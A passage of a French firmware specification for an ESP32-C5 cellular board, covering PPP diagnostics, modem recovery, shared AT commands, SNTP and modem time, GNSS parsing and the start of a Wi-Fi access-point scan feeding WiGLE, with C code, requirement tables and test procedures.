**Logs.** I : signal, IP obtenue. W : IP perdue. E : modem muet, SIM, enregistrement. D : réponses AT brutes. Pour voir les échanges internes d'esp\_modem et de PPP en debug : `esp_log_level_set("*", ESP_LOG_DEBUG)` le temps d'un essai.

**Debug.** `CONFIG_LWIP_PPP_DEBUG_ON` (traces PPP de lwIP : LCP, IPCP), abonnement à `NETIF_PPP_STATUS` pour les codes d'erreur PPP, analyseur logique ou second adaptateur USB-série en écoute sur TX/RX pour voir les octets réels. `esp_netif_get_dns_info()` pour vérifier les DNS reçus.

**RAM.** Tampons UART (4 + 1 Ko), tampon DTE (2 Ko), pile de la tâche de réception (4 Ko), interface PPP et pile lwIP. Mesurer `diag_print_mem()` avant et après `cellular_start()` puis après l'obtention de l'IP, et consigner l'écart.

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F3-T1 | Système | 10 démarrages à froid. | IP obtenue à chaque fois en moins de 90 s ; durée consignée. |
| F3-T2 | Intégration | `esp_modem_get_signal_quality()` toutes les 10 s pendant 10 min, avec des résolutions DNS en boucle. | Aucune erreur AT, aucune perte d'IP. |
| F3-T3 | Robustesse | Démarrer sans SIM, puis avec SIM à PIN, puis modem éteint. | Erreur explicite (E) dans chaque cas, retour d'erreur, aucun redémarrage. |
| F3-T4 | Robustesse | APN faux. | Pas d'IP, erreur PPP journalisée, aucun plantage. |
| F3-T5 | Analyse | `diag_print_mem()` avant / après. | Coût mémoire de la liaison consigné. |

## F4 — Reconnexion et récupération du modem

**Objectif.** Revenir seul à l'état connecté après une perte de réseau, un modem bloqué ou un redémarrage de l'ESP32 seul, sans perdre les sessions en attente quand ce n'est pas nécessaire.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F4-01 | Après une perte d'IP, la connexion est rétablie sans intervention dès que le réseau revient (moins de 3 min après le retour de couverture). | DOIT | T |
| F4-02 | Escalade : relance PPP / CMUX, puis redémarrage matériel du modem, puis redémarrage de l'ESP32 si le modem ne répond plus. | DOIT | T |
| F4-03 | Délai croissant entre essais (10, 20, 40 s… plafonné à 5 min). | DOIT | T |
| F4-04 | Une simple absence de couverture ne provoque jamais de redémarrage de l'ESP32 (la file de sessions est en RAM). | DOIT | T |
| F4-05 | Au démarrage, un modem resté en CMUX est récupéré. | DOIT | T |
| F4-06 | Compteurs : reconnexions, redémarrages matériels du modem. | DEVRAIT | D |

**Possible / pas possible.** Le firmware ne crée pas de couverture : sans réseau, il ne peut qu'attendre. Sans broche PWRKEY ou RESET reliée au modem, un modem figé n'est récupérable que par coupure d'alimentation manuelle : `esp_restart()` ne redémarre que l'ESP32. PPP « connecté » ne prouve pas qu'Internet répond : la panne silencieuse (NAT expiré, coupure côté opérateur) n'est détectée que par MQTT (F11). Un redémarrage de l'ESP32 efface la file de sessions en RAM.

**Fonctionnement.** `cellular_supervise()` est appelée chaque seconde depuis `cloud_task` (pas de tâche supplémentaire). Elle ne fait rien tant que l'IP est là. Après 30 s sans IP, elle applique un essai, puis attend un délai qui double à chaque échec.

| État constaté | Action | Redémarrage ESP32 |
| --- | --- | --- |
| Modem répond, pas enregistré (pas de couverture) | Attendre, délai plafonné à 5 min | Jamais |
| Modem répond, enregistré, pas d'IP | Sortie de CMUX puis réentrée (relance PPP) | Non |
| Modem ne répond plus à `AT` | Redémarrage matériel par PWRKEY, puis réinitialisation | Après 2 redémarrages matériels sans effet |

**Implémentation** — `components/cellular/recovery.c`

```c
#include "driver/gpio.h"
#include "esp_timer.h"

static int64_t s_lost_us, s_next_us;
static int s_fail, s_hw_resets_seq;
static uint32_t s_reconnects, s_hw_resets;

static void modem_power_cycle(void)        // polarité et durées : datasheet du modem + schéma
{
    gpio_set_level(MODEM_PWRKEY, 1); vTaskDelay(pdMS_TO_TICKS(MODEM_PWRKEY_MS));   // extinction
    gpio_set_level(MODEM_PWRKEY, 0); vTaskDelay(pdMS_TO_TICKS(MODEM_OFF_WAIT_MS));
    gpio_set_level(MODEM_PWRKEY, 1); vTaskDelay(pdMS_TO_TICKS(MODEM_PWRKEY_MS));   // allumage
    gpio_set_level(MODEM_PWRKEY, 0); vTaskDelay(pdMS_TO_TICKS(MODEM_BOOT_WAIT_MS));
}

static bool modem_alive(void)
{
    for (int i = 0; i < 3; i++) {
        if (esp_modem_sync(s_dce) == ESP_OK) return true;
        vTaskDelay(pdMS_TO_TICKS(1000));
    }
    return false;
}

void cellular_supervise(void)              // appelée chaque seconde par cloud_task
{
    int64_t now = esp_timer_get_time();
    if (cellular_is_connected()) { s_lost_us = 0; s_fail = 0; s_hw_resets_seq = 0; return; }
    if (s_lost_us == 0) { s_lost_us = now; s_next_us = now + 30LL * 1000000; return; }
    if (now < s_next_us) return;

    ESP_LOGW(TAG, "pas d'IP depuis %lld s, essai %d", (now - s_lost_us) / 1000000, s_fail + 1);
    esp_modem_set_mode(s_dce, ESP_MODEM_MODE_COMMAND);        // ferme PPP et CMUX

    if (!modem_alive()) {
        if (s_hw_resets_seq >= 2) { ESP_LOGE(TAG, "modem muet après 2 redémarrages"); esp_restart(); }
        ESP_LOGW(TAG, "modem muet : redémarrage matériel");
        modem_power_cycle(); s_hw_resets++; s_hw_resets_seq++;
    } else if (!wait_registered(10)) {
        ESP_LOGW(TAG, "pas de couverture");
    } else {
        esp_err_t err = esp_modem_set_mode(s_dce, ESP_MODEM_MODE_CMUX);
        s_reconnects++;
        ESP_LOGI(TAG, "relance PPP : %s", esp_err_to_name(err));
    }
    s_fail++;
    int d = 10 << (s_fail < 5 ? s_fail - 1 : 5);               // 10, 20, 40, 80, 160, 320
    if (d > 300) d = 300;
    s_next_us = esp_timer_get_time() + (int64_t)d * 1000000;
    ESP_LOGI(TAG, "prochain contrôle dans %d s", d);
}
```

Au démarrage (dans `cellular_start()`, avant la boucle `esp_modem_sync`) : si le modem ne répond pas, tenter `esp_modem_set_mode(s_dce, ESP_MODEM_MODE_DETECT)` puis `ESP_MODEM_MODE_COMMAND` pour sortir d'un CMUX resté ouvert ; à défaut, `modem_power_cycle()`.

**Étapes de dev**

1. Configurer la broche PWRKEY (`gpio_config`, sortie, niveau repos) et valider `modem_power_cycle()` seule : le modem s'éteint puis répond à `AT`.
2. Ajouter `cellular_supervise()` sans l'escalade matérielle, tester la relance PPP (antenne retirée).
3. Ajouter l'escalade matérielle et le redémarrage.
4. Ajouter la récupération au démarrage (F4-05).
5. Exposer les compteurs `cellular_get_stats()` pour F14.

**Points d'attention.** La polarité de PWRKEY dépend du schéma (transistor inverseur ou non) et la durée d'impulsion du modem : vérifier les deux. Un redémarrage matériel bloque `cloud_task` plusieurs dizaines de secondes : appeler `esp_task_wdt_reset()` entre les étapes, ou régler le watchdog en conséquence (F14). Ne jamais lancer la récupération depuis le handler `IP_EVENT_PPP_LOST_IP`. Pendant la récupération, `cellular_at()` (F5) doit renvoyer une erreur immédiate plutôt qu'attendre.

**Logs.** W : perte, essai n, modem muet, pas de couverture. I : relance PPP et résultat, délai suivant. E : redémarrage forcé.

**Debug.** Simuler les pannes : antenne retirée (couverture), `AT+CFUN=4` envoyé par `cellular_at()` (radio coupée, modem vivant), alimentation du modem coupée (modem muet), bouton EN de l'ESP32 (CMUX resté ouvert). Les journaux W/I montrent quelle branche est prise.

**RAM.** Négligeable. Vérifier qu'un cycle sortie / réentrée CMUX ne fait pas baisser le minimum de RAM (F4-T4).

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F4-T1 | Robustesse | Antenne retirée 2 min puis remise. | IP de retour moins de 3 min après la remise ; aucun redémarrage. |
| F4-T2 | Robustesse | Alimentation du modem coupée 30 s puis rétablie. | Branche « modem muet », puis IP de retour ; compteur de redémarrages matériels incrémenté. |
| F4-T3 | Robustesse | Reset de l'ESP32 (bouton EN) pendant que PPP est actif. | IP obtenue au redémarrage suivant sans couper le modem. |
| F4-T4 | Endurance | 20 cycles antenne retirée / remise. | 20 reprises ; minimum de RAM stable à 2 Ko près. |
| F4-T5 | Robustesse | Antenne retirée 30 min. | Aucun redémarrage de l'ESP32 ; intervalle entre essais plafonné à 5 min ; sessions toujours produites. |

## F5 — Commandes AT partagées et qualité du signal

**Objectif.** Offrir à tout le firmware (GPS, heure, état) un accès sûr au canal de commandes du modem, une commande à la fois, avec délai et erreur explicites.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F5-01 | Une seule commande AT en cours à un instant donné, quel que soit l'appelant (mutex). | DOIT | T |
| F5-02 | Chaque appel a un délai maximal et renvoie `ESP_OK`, `ESP_FAIL` (ERROR), `ESP_ERR_TIMEOUT` ou `ESP_ERR_INVALID_STATE`. | DOIT | T |
| F5-03 | Pendant une récupération (F4), les appels échouent immédiatement au lieu d'attendre. | DOIT | T |
| F5-04 | `cellular_get_signal_dbm()` renvoie la puissance reçue en dBm, ou une erreur si inconnue (CSQ 99). | DEVRAIT | T |
| F5-05 | En D, chaque commande est journalisée avec son résultat et sa durée. | DEVRAIT | D |

**Possible / pas possible.** En mode CMUX, les commandes passent pendant que PPP transfère des données. Les réponses plus longues que `CONFIG_ESP_MODEM_C_API_STR_MAX` (128 octets par défaut) sont tronquées par l'API C : augmenter cette option si une réponse GNSS dépasse. Les messages spontanés du modem (URC) ne sont pas remontés par `esp_modem_at()`. Aucun appel depuis une ISR ou un handler d'événement.

**Fonctionnement.** `cellular_at()` prend un mutex avec le délai de l'appelant, transmet la commande à esp\_modem (canal commandes du CMUX), attend `OK` / `ERROR` ou l'expiration, puis rend le mutex. La récupération de F4 prend le même mutex et lève un indicateur `s_recovering`.

**Implémentation** — `components/cellular/at.c`

```c
#include "freertos/semphr.h"
#include "esp_timer.h"

static SemaphoreHandle_t s_at_mutex;            // créé dans cellular_start()
static volatile bool s_recovering;              // levé par cellular_supervise()

esp_err_t cellular_at(const char *cmd, char *resp, size_t len, uint32_t timeout_ms)
{
    if (!s_dce || s_recovering) return ESP_ERR_INVALID_STATE;
    if (len < CONFIG_ESP_MODEM_C_API_STR_MAX) return ESP_ERR_INVALID_SIZE;
    if (xSemaphoreTake(s_at_mutex, pdMS_TO_TICKS(timeout_ms)) != pdTRUE) return ESP_ERR_TIMEOUT;
    int64_t t0 = esp_timer_get_time();
    resp[0] = '\0';
    esp_err_t err = esp_modem_at(s_dce, cmd, resp, timeout_ms);
    xSemaphoreGive(s_at_mutex);
    ESP_LOGD(TAG, "%s -> %s en %lld ms : \"%s\"", cmd, esp_err_to_name(err),
             (esp_timer_get_time() - t0) / 1000, resp);
    return err;
}

int csq_to_dbm(int csq)                          // pur, testable
{
    if (csq < 0 || csq > 31) return 0;           // 99 = inconnu
    return -113 + 2 * csq;                       // 0 -> -113, 31 -> -51
}

esp_err_t cellular_get_signal_dbm(int *dbm)
{
    int rssi = 99, ber = 99;
    if (!s_dce || s_recovering) return ESP_ERR_INVALID_STATE;
    if (xSemaphoreTake(s_at_mutex, pdMS_TO_TICKS(2000)) != pdTRUE) return ESP_ERR_TIMEOUT;
    esp_err_t err = esp_modem_get_signal_quality(s_dce, &rssi, &ber);
    xSemaphoreGive(s_at_mutex);
    if (err != ESP_OK) return err;
    if (rssi == 99) return ESP_ERR_NOT_FOUND;
    *dbm = csq_to_dbm(rssi);
    return ESP_OK;
}
```

Dans `cellular_supervise()` (F4), encadrer la récupération : `s_recovering = true; xSemaphoreTake(s_at_mutex, portMAX_DELAY);` … `xSemaphoreGive(s_at_mutex); s_recovering = false;`. C'est le seul `portMAX_DELAY` admis : tout autre détenteur du mutex le rend après au plus son propre délai.

**Étapes de dev**

1. Créer le mutex dans `cellular_start()` ; écrire `cellular_at()` et `csq_to_dbm()`.
2. Test unitaire de `csq_to_dbm()` (sous `CONFIG_APP_SELFTEST`).
3. Remplacer tout appel direct à `esp_modem_*` hors de `cellular` par `cellular_at()`.
4. Intégrer l'indicateur et le mutex dans `cellular_supervise()`.
5. Lancer le test de concurrence F5-T1.

**Points d'attention.** Les délais dépendent de la commande : 300 ms suffisent pour `AT+CSQ`, une lecture GNSS peut dépasser 1 s, `AT+COPS=?` plusieurs minutes (à éviter). Ne jamais garder le mutex pendant un `vTaskDelay`. Le tampon `resp` est rempli même partiellement : le remettre à zéro avant l'appel (fait ci-dessus). L'indicateur `s_recovering` est lu sans verrou : c'est un simple raccourci, le mutex reste la vraie protection.

**Logs.** D : chaque commande (texte, résultat, durée, réponse). W : délai dépassé répété sur la même commande.

**Debug.** `esp_log_level_set("cellular", ESP_LOG_DEBUG)` pour tracer toutes les commandes ; en cas de réponses mélangées, chercher un appel `esp_modem_*` qui contourne `cellular_at()` (`grep -rn esp_modem_ components/ main/`).

**RAM.** Un mutex (≈ 100 o). Les tampons de réponse sont à la charge de l'appelant : 128 o minimum, sur sa pile ou en statique.

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F5-T1 | Intégration | Deux tâches de test envoient en boucle `AT+CSQ` et `AT+CEREG?` pendant 5 min. | Chaque réponse correspond à sa commande (aucun préfixe croisé) ; aucune perte d'IP. |
| F5-T2 | Robustesse | `AT+COPS=?` avec un délai de 1 s. | `ESP_ERR_TIMEOUT`, puis la commande suivante réussit. |
| F5-T3 | Robustesse | Appel pendant une récupération (alimentation modem coupée). | Retour immédiat `ESP_ERR_INVALID_STATE` (moins de 10 ms). |
| F5-T4 | Unitaire | `csq_to_dbm(0)`, `(15)`, `(31)`, `(99)`. | −113, −83, −51, 0. |

## F6 — Heure système

**Objectif.** Disposer de l'heure UTC exacte pour horodater les sessions, vérifier les certificats TLS et juger l'âge d'une position, et savoir à tout moment si elle est fiable.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F6-01 | Synchronisation SNTP démarrée dès la première IP ; heure juste à ± 2 s en moins de 30 s. | DOIT | T |
| F6-02 | `time_is_valid()` indique si l'heure a été réglée depuis le démarrage. | DOIT | T |
| F6-03 | Si SNTP échoue, repli sur l'horloge du modem (`AT+CCLK?`) quand elle est plausible. | DEVRAIT | T |
| F6-04 | Toutes les heures échangées sont en UTC (secondes Unix). | DOIT | I |
| F6-05 | Tant que l'heure est invalide, les sessions portent `t = 0` et un indicateur. | DOIT | T |

**Possible / pas possible.** SNTP donne une précision de l'ordre de quelques dizaines de millisecondes sur la 4G, largement suffisante. Sans pile de sauvegarde, l'heure est perdue à chaque redémarrage et vaut 1970 jusqu'à la synchronisation. L'horloge du modem n'est juste que si l'opérateur diffuse l'heure (NITZ), ce qui n'est pas garanti. L'heure GNSS existe aussi (champ UTC du fix) mais n'est disponible qu'avec un fix (PEUT).

**Fonctionnement.** Le client SNTP d'ESP-IDF interroge le serveur via lwIP, règle l'heure système (`settimeofday`) et appelle le callback de synchronisation ; il resynchronise ensuite toutes les heures. Les durées et âges se calculent toujours avec `esp_timer_get_time()` (monotone), jamais avec l'heure système, qui peut sauter.

**Implémentation** — `components/cellular/time.c` (`PRIV_REQUIRES esp_netif`)

```c
#include <stdio.h>
#include <string.h>
#include <time.h>
#include <sys/time.h>
#include "esp_netif_sntp.h"

#define EPOCH_2025 1735689600

static void on_sync(struct timeval *tv)
{
    ESP_LOGI(TAG, "heure synchronisée (SNTP) : %lld", (long long)tv->tv_sec);
}

void time_start(void)                         // appelée une fois, après la première IP
{
    esp_sntp_config_t c = ESP_NETIF_SNTP_DEFAULT_CONFIG("pool.ntp.org");
    c.sync_cb = on_sync;
    esp_netif_sntp_init(&c);
}

bool time_is_valid(void) { return time(NULL) > EPOCH_2025; }

// "+CCLK: \"26/12/07,13:33:00+04\"" -> secondes UTC ; fuseau en quarts d'heure
bool cclk_parse(const char *r, time_t *out)   // pure, testable
{
    int yy, MM, dd, hh, mm, ss, tz;
    const char *p = strstr(r, "+CCLK:");
    if (!p || sscanf(p, "+CCLK: \"%d/%d/%d,%d:%d:%d%d\"", &yy, &MM, &dd, &hh, &mm, &ss, &tz) != 7)
        return false;
    if (yy < 25 || yy > 69) return false;     // horloge non réglée par le réseau (80/01/06, 70/01/01)
    struct tm t = { .tm_year = yy + 100, .tm_mon = MM - 1, .tm_mday = dd,
                    .tm_hour = hh, .tm_min = mm, .tm_sec = ss };
    *out = mktime(&t) - tz * 15 * 60;         // TZ système = UTC0
    return true;
}

esp_err_t time_from_modem(void)
{
    char r[CONFIG_ESP_MODEM_C_API_STR_MAX]; time_t t;
    ESP_RETURN_ON_ERROR(cellular_at("AT+CCLK?", r, sizeof r, 1000), TAG, "CCLK");
    if (!cclk_parse(r, &t)) return ESP_ERR_INVALID_RESPONSE;
    struct timeval tv = { .tv_sec = t };
    settimeofday(&tv, NULL);
    ESP_LOGW(TAG, "heure réglée depuis le modem : %lld", (long long)t);
    return ESP_OK;
}
```

Dans `app_main` : `setenv("TZ", "UTC0", 1); tzset();` avant tout calcul. Après `time_start()`, si `esp_netif_sntp_sync_wait(pdMS_TO_TICKS(30000))` renvoie `ESP_ERR_TIMEOUT`, appeler `time_from_modem()`.

**Étapes de dev**

1. `time_start()` et `time_is_valid()` ; log de l'heure à la synchronisation.
2. Test unitaire de `cclk_parse()` avec des chaînes copiées du modem.
3. Repli `time_from_modem()` après 30 s sans synchronisation.
4. Utiliser `time_is_valid()` dans la session (F10) et avant TLS (F11).

**Points d'attention.** Ne pas appeler `esp_netif_sntp_init()` deux fois (après chaque reconnexion) : une seule initialisation suffit, le client relance seul. `mktime()` interprète en heure locale : le fuseau système doit être `UTC0`. `time_t` fait 64 bits : utiliser `%lld` avec un cast. Le pool NTP doit être résolu par DNS : sans DNS fonctionnel, pas de SNTP.

**Logs.** I : heure synchronisée (SNTP). W : repli sur le modem, ou heure encore invalide après 30 s. D : réponse CCLK brute.

**Debug.** `CONFIG_LOG_TIMESTAMP_SOURCE_SYSTEM` affiche l'heure réelle dans chaque ligne de log une fois réglée. `CONFIG_LWIP_SNTP_UPDATE_DELAY` règle l'intervalle de resynchronisation. Pour tester le repli, configurer un nom de serveur inexistant.

**RAM.** Client SNTP : quelques centaines d'octets.

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F6-T1 | Système | Démarrage, comparaison avec une horloge de référence. | Heure synchronisée moins de 30 s après l'IP, écart ≤ 2 s. |
| F6-T2 | Robustesse | Serveur SNTP inexistant. | Repli modem journalisé (W) ; heure plausible si le réseau la fournit, sinon toujours invalide et signalée. |
| F6-T3 | Intégration | Session lancée avant la première IP. | `t = 0` et indicateur « heure invalide » dans la session. |
| F6-T4 | Unitaire | `cclk_parse("+CCLK: \"26/12/07,13:33:00+04\"")`. | Retourne vrai et 1796646780 (2026-12-07 12:33:00 UTC). Chaîne avec année 80 : faux. |

## F7 — Position GNSS

**Objectif.** Lire la position du récepteur GNSS intégré au modem par commandes AT, pendant que PPP reste actif, et la livrer sous forme de `gps_position_t` avec un indicateur de validité fiable.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F7-01 | Le GNSS est allumé au démarrage (`gps_init()`), pas juste avant chaque session. | DOIT | T |
| F7-02 | `gps_read(&pos, GPS_WAIT_S)` rend la main au plus tard après `GPS_WAIT_S` + 2 s, avec ou sans fix. | DOIT | T |
| F7-03 | `valid = false` si pas de fix, réponse illisible, coordonnées hors de \[−90, 90\] / \[−180, 180\] ou égales à (0, 0). | DOIT | T |
| F7-04 | Le décodage (`gps_parse()`) est une fonction pure, testée sur des réponses réelles copiées du modem. | DOIT | T |
| F7-05 | Les lectures GNSS ne coupent pas PPP. | DOIT | T |
| F7-06 | Le premier fix après démarrage à froid et la durée de chaque lecture sont journalisés. | DEVRAIT | D |

**Possible / pas possible.** Le GNSS du modem a besoin du ciel : en intérieur, pas de fix, et c'est un fonctionnement normal, pas une panne. Le premier fix à froid prend de 30 s à plusieurs minutes ; un `GPS_WAIT_S` de 10 s ne suffit donc qu'une fois le récepteur « chaud ». Précision typique : quelques mètres dehors, rien de garanti près des bâtiments. Les commandes GNSS dépendent du modèle de modem (SIMCom `AT+CGPS` / `AT+CGPSINFO`, Quectel `AT+QGPS` / `AT+QGPSLOC`…) : celles de ce document sont l'exemple SIMCom et **doivent être vérifiées dans le manuel AT de ton modem**. Certains modems refusent le GNSS pendant une session de données ou partagent l'antenne : à constater en F7-T3 avant d'aller plus loin. Le nombre de satellites et le HDOP ne sont pas fournis par toutes les commandes (champ à 0 dans ce cas).

**Fonctionnement.** `gps_init()` envoie la commande d'allumage. `gps_read()` interroge la position toutes les secondes via `cellular_at()` (F5) jusqu'au fix ou jusqu'au délai. Format SIMCom : `+CGPSINFO: <lat>,<N/S>,<lon>,<E/W>,<date>,<heure UTC>,<alt>,<vitesse>,<cap>` ; sans fix, tous les champs sont vides (`+CGPSINFO: ,,,,,,,,`). Latitude et longitude sont au format NMEA `ddmm.mmmm` / `dddmm.mmmm` : degrés = partie entière de v / 100, plus le reste divisé par 60.

**Implémentation** — `components/gps/gps_parse.c` (sans ESP-IDF : compilable et testable sur PC)

```c
#include <stdbool.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <time.h>
#include "types.h"

static int split(char *s, char **f, int max)      // conserve les champs vides (contrairement à strtok)
{
    int n = 0;
    f[n++] = s;
    for (; *s && n < max; s++)
        if (*s == ',') { *s = '\0'; f[n++] = s + 1; }
    return n;
}

static double nmea_to_deg(const char *v, char hemi)
{
    double x = atof(v);
    int d = (int)(x / 100);
    double deg = d + (x - d * 100.0) / 60.0;
    return (hemi == 'S' || hemi == 'W') ? -deg : deg;
}

// Retour : false = réponse illisible ; true = réponse comprise (pos->valid dit s'il y a un fix)
bool gps_parse(const char *resp, gps_position_t *p)
{
    char buf[128], *f[12];
    memset(p, 0, sizeof *p);
    const char *s = strstr(resp, "+CGPSINFO:");
    if (!s) return false;
    for (s += 10; *s == ' '; s++) {}
    strncpy(buf, s, sizeof buf - 1); buf[sizeof buf - 1] = '\0';
    buf[strcspn(buf, "\r\n")] = '\0';
    if (split(buf, f, 12) < 9) return false;
    if (f[0][0] == '\0') return true;                 // pas de fix

    p->lat   = nmea_to_deg(f[0], f[1][0]);
    p->lon   = nmea_to_deg(f[2], f[3][0]);
    p->alt_m = (float)atof(f[6]);
    int dd, mo, yy, hh, mi, ss;
    if (sscanf(f[4], "%2d%2d%2d", &dd, &mo, &yy) == 3 && sscanf(f[5], "%2d%2d%2d", &hh, &mi, &ss) == 3) {
        struct tm t = { .tm_year = yy + 100, .tm_mon = mo - 1, .tm_mday = dd,
                        .tm_hour = hh, .tm_min = mi, .tm_sec = ss };
        p->utc = mktime(&t);                          // TZ = UTC0 (F6)
    }
    p->valid = p->lat >= -90 && p->lat <= 90 && p->lon >= -180 && p->lon <= 180
               && !(p->lat == 0 && p->lon == 0);
    return true;
}
```

`components/gps/gps.c`

```c
#include "esp_timer.h"
#include "cellular.h"
#include "gps.h"
#include "app_config.h"            // GNSS_CMD_ON "AT+CGNSSPWR=1" (A76xx), GNSS_CMD_READ "AT+CGPSINFO"

static const char *TAG = "gps";
static int64_t s_boot_us; static bool s_first_fix;

esp_err_t gps_init(void)
{
    char r[CONFIG_ESP_MODEM_C_API_STR_MAX];
    s_boot_us = esp_timer_get_time();
    esp_err_t err = cellular_at(GNSS_CMD_ON, r, sizeof r, AT_TIMEOUT_MS);
    if (err == ESP_FAIL) ESP_LOGW(TAG, "allumage refusé (déjà allumé ?) : %s", r);
    else if (err != ESP_OK) ESP_LOGE(TAG, "allumage : %s", esp_err_to_name(err));
    return err == ESP_FAIL ? ESP_OK : err;
}

esp_err_t gps_read(gps_position_t *pos, int wait_s)
{
    char r[CONFIG_ESP_MODEM_C_API_STR_MAX];
    int64_t t0 = esp_timer_get_time(), end = t0 + (int64_t)wait_s * 1000000;
    memset(pos, 0, sizeof *pos);
    do {
        if (cellular_at(GNSS_CMD_READ, r, sizeof r, 1500) == ESP_OK) {
            ESP_LOGD(TAG, "réponse brute \"%s\"", r);
            if (!gps_parse(r, pos)) ESP_LOGW(TAG, "réponse illisible");
            else if (pos->valid) {
                if (!s_first_fix) { s_first_fix = true;
                    ESP_LOGI(TAG, "premier fix %lld s après démarrage", (esp_timer_get_time() - s_boot_us) / 1000000); }
                ESP_LOGI(TAG, "fix %.5f,%.5f en %lld ms", pos->lat, pos->lon, (esp_timer_get_time() - t0) / 1000);
                return ESP_OK;
            }
        }
        vTaskDelay(pdMS_TO_TICKS(1000));
    } while (esp_timer_get_time() < end);
    ESP_LOGW(TAG, "pas de fix en %d s", wait_s);
    return ESP_ERR_TIMEOUT;
}
```

**Étapes de dev**

1. Dans le manuel AT, relever les commandes d'allumage, de lecture et d'extinction ; les mettre dans `app_config.h` (`GNSS_CMD_ON`, `GNSS_CMD_READ`).
2. Depuis un test temporaire, envoyer ces commandes avec `cellular_at()` et copier trois réponses réelles : avec fix (dehors), sans fix, `ERROR`.
3. Écrire `gps_parse()` et ses tests (F7-T1) ; adapter le format si ton modem n'est pas un SIMCom.
4. Écrire `gps_init()` et `gps_read()` ; mesurer le premier fix dehors.
5. Vérifier que PPP survit aux lectures (F7-T3).

**Points d'attention.** `%f` dans les logs : supporté par le `printf` d'ESP-IDF mais coûteux en pile, garder 4 Ko minimum pour la tâche appelante. `strtok` saute les champs vides et décale tout : ne pas l'utiliser ici. Le signe vient du champ N/S ou E/W, pas du nombre. Un fix peut être ancien : comparer `pos->utc` à l'heure système (F6) si l'âge compte. Ne jamais allumer / éteindre le GNSS à chaque session : chaque allumage repart d'un démarrage plus froid.

**Logs.** I : premier fix (délai depuis le démarrage), fix (position, durée). W : pas de fix après `GPS_WAIT_S`, réponse illisible, allumage refusé. D : réponse brute.

**Debug.** `esp_log_level_set("gps", ESP_LOG_DEBUG)` pour voir chaque réponse brute ; coller lat,lon dans une carte en ligne pour vérifier l'emplacement. En cas de refus du GNSS, tester les mêmes commandes au terminal série sur le modem seul (sans ESP32) pour séparer problème de modem et problème de firmware.

**RAM.** Négligeable : tampon de réponse de 128 o sur la pile de l'appelant (`scan_task`).

**Tests**

| ID | Type | Procédure | Critère d'acceptation |
| --- | --- | --- | --- |
| F7-T1 | Unitaire | `gps_parse()` sur `"+CGPSINFO: 4851.3960,N,00221.1320,E,071226,123300.0,35.0,0.0,0"`, sur `"+CGPSINFO: ,,,,,,,,"` et sur `"ERROR"`. | 1) vrai, valid, 48,85660 / 2,35220 (± 1e-5), utc = 1796646780. 2) vrai, non valid. 3) faux. |
| F7-T2 | Système | Carte dehors, ciel dégagé, 10 lectures. | Fix à chaque lecture une fois chaud ; position à moins de 30 m du point réel. |
| F7-T3 | Intégration | Lectures en boucle chaque seconde pendant 10 min, PPP actif, ping MQTT en parallèle. | Aucune perte d'IP ; aucune réponse croisée. |
| F7-T4 | Robustesse | Carte en intérieur. | `ESP_ERR_TIMEOUT` après `GPS_WAIT_S` (± 2 s), `valid = false`, la session continue. |
| F7-T5 | Système | Démarrage à froid dehors. | Délai du premier fix journalisé et consigné. |

## F8 — Scan Wi-Fi (capture maximale)

**Objectif.** Repérer le plus grand nombre possible de points d'accès sur 2,4 et 5 GHz et en garder tout ce que l'ESP32-C5 sait lire, sans jamais s'y connecter. Ces champs alimentent les lignes WiGLE (F12) et un flux détaillé optionnel.

**Exigences**

| ID | Exigence | Niveau | Vérif. |
| --- | --- | --- | --- |
| F8-01 | `WIFI_SCAN_PASSES` balayages par session (2 par défaut) sur toutes les voies autorisées par le code pays, 2,4 et 5 GHz, SSID cachés inclus ; fusion par BSSID en gardant le meilleur RSSI. | DOIT | T |
| F8-02 | Tous les enregistrements du pilote sont lus un par un : aucun réseau perdu faute de tampon intermédiaire. Au-delà de `WIFI_MAX`, le plus faible est remplacé et le nombre d'ignorés est compté. | DOIT | T |
| F8-03 | Par réseau : BSSID, SSID (vide si caché), RSSI max, voie primaire et secondaire, largeur de bande, mode d'authentification, chiffrements unicast et groupe, modes PHY (b, g, n, a, ac, ax, LR), WPS, FTM (répondeur, initiateur), code pays annoncé, instant de l'observation. | DOIT | T |
| F8-04 | Aucune connexion ; configuration Wi-Fi en RAM seulement. | DOIT | I |
| F8-05 | Durée et nombre de réseaux journalisés pour chaque passe. | DOIT | D |
| F8-06 | 50 scans consécutifs sans erreur ni baisse du minimum de RAM. | DOIT | T |
| F8-07 | Une passe passive toutes les `WIFI_PASSIVE_EVERY` sessions, pour les points d'accès qui ne répondent pas aux sondes. | DEVRAIT | T |
| F8-08 | Capture des balises en mode promiscuous pour lire les RCOI (colonne WiGLE `RCOIs`) et révéler les SSID cachés dans les réponses de sonde. | PEUT | T |

**Possible / pas possible avec l'ESP32-C5.** Le C5 écoute 2,4 GHz (2412–2484 MHz) et 5 GHz (5180–5885 MHz) en Wi-Fi 6 ; il ne voit pas le 6 GHz (Wi-Fi 6E / 7). Le scan ne liste que les **points d'accès** : téléphones et ordinateurs clients n'y apparaissent pas (ils ne seraient visibles que par capture promiscuous, et WiGLE n'a pas de type pour eux). L'API de scan ne donne ni les RCOI (Hotspot 2.0), ni l'intervalle de balise, ni la charge du BSS : seule la capture promiscuous (F8-08) y accède. En Europe, les voies 5 GHz 52 à 140 (DFS) n'acceptent que l'écoute passive : le pilote les balaie sans émettre, plus lentement. Le code pays fixe les voies légales en émission ; on ne l'élargit pas. Plus on passe de temps par voie, plus on trouve de réseaux faibles : c'est un compromis avec la durée de session (F10).

